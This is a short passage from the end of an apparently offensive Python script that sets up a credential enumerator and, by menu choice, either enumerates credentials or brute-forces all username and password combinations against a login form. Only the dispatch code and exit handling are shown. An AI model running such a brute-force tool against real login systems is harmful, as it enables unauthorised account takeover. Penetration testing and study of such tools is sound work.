        username_field_name=username_field_name,
        password_field_name=password_field_name,
        log_dir=log_dir,
        report_dir=report_dir
    )

    if choice == '1':
        enumerator.enumerate_credentials(sys.argv[1], sys.argv[2])
    else:
        # brute-force all combos (no prior enumeration)
        enumerator.brute_force_all(sys.argv[1], sys.argv[2])


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nExiting Program...")
        exit()

